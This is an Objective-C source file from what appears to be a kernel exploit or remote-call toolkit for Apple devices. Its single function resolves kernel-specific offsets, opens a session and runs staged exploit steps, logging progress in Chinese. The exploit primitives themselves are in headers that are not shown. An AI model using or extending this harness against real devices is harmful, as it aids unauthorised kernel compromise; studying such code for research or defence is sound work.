#import <Foundation/Foundation.h>
#import "remotecall.h"
#import "rc_compat.h"
#import "demo_target.h"
#import "bulk_session_lease.h"

int qz_term_overlay_run(void) {
    NSString *e = nil;
    if (!RCDemoResolveTarget(&e)) {
        printf("[rcx] 布局解析失败: %s\n", e ? e.UTF8String : "?");
        fflush(stdout);
        return -9;
    }
    const RCDemoLayout *L = RCDemoCurrentLayout();
    if (L) {
        printf("[rcx] 布局 OK: target=%lu va_bits=%u pid_hash=0x%llx lockRet=0x%llx spill=%d excAction=%u\n",
               (unsigned long)L->target, L->kernel_va_bits,
               (unsigned long long)L->pid_hash_descriptor,
               (unsigned long long)L->tro_lock_return,
               L->tro_spill_from_fp, L->exception_action_size);
        fflush(stdout);
    }
    if (!rc_compat_init()) { printf("[rcx] rc_compat_init 失败\n"); fflush(stdout); return -10; }
    if (!RCBulkSessionBegin(&e)) {
        printf("[rcx] bulk session begin 失败: %s\n", e ? e.UTF8String : "?");
        fflush(stdout);
        return -11;
    }
    int st = rc_run(^(NSInteger stage) {
        printf("[rcx] stage=%ld\n", (long)stage);
        fflush(stdout);
    });
    RCBulkSessionEnd(&e);
    printf("[rcx] rc_run 返回 %d\n", st);
    fflush(stdout);
    return st;
}
